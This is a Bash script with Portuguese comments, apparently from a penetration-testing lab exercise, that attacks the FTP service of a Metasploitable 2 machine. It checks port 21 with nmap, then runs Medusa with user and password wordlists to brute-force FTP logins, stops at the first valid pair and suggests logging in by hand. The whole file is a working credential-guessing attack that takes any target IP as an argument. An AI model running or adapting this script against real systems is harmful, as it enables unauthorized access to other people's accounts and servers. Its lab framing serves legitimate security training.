#!/bin/bash
# ============================================================
# 01_ftp_bruteforce.sh
# Ataque de forca bruta ao servico FTP do Metasploitable 2
# usando o Medusa, em ambiente de laboratorio isolado.
#
# PRE-REQUISITOS:
#   - Kali Linux com Medusa instalado (ja vem por padrao)
#   - Metasploitable 2 ligado na mesma rede host-only
#   - IP do alvo confirmado com nmap antes de rodar o ataque
#
# USO:
#   chmod +x 01_ftp_bruteforce.sh
#   ./01_ftp_bruteforce.sh <IP_DO_ALVO>
# ============================================================

set -euo pipefail

ALVO="${1:-}"
WORDLIST_USUARIOS="../wordlists/usuarios.txt"
WORDLIST_SENHAS="../wordlists/senhas.txt"

if [ -z "$ALVO" ]; then
  echo "Uso: $0 <IP_DO_ALVO>"
  echo "Exemplo: $0 192.168.56.102"
  exit 1
fi

echo "[1/3] Verificando se a porta 21 (FTP) esta aberta em $ALVO ..."
nmap -p 21 "$ALVO"

echo ""
echo "[2/3] Iniciando ataque de forca bruta via FTP com Medusa ..."
echo "Alvo: $ALVO | Usuarios: $WORDLIST_USUARIOS | Senhas: $WORDLIST_SENHAS"
echo ""

medusa -h "$ALVO" \
       -U "$WORDLIST_USUARIOS" \
       -P "$WORDLIST_SENHAS" \
       -M ftp \
       -t 4 \
       -f

echo ""
echo "[3/3] Ataque finalizado. A flag -f interrompe o Medusa assim que a"
echo "primeira combinacao valida de usuario/senha for encontrada."
echo ""
echo "Validacao manual do acesso encontrado:"
echo "  ftp $ALVO"
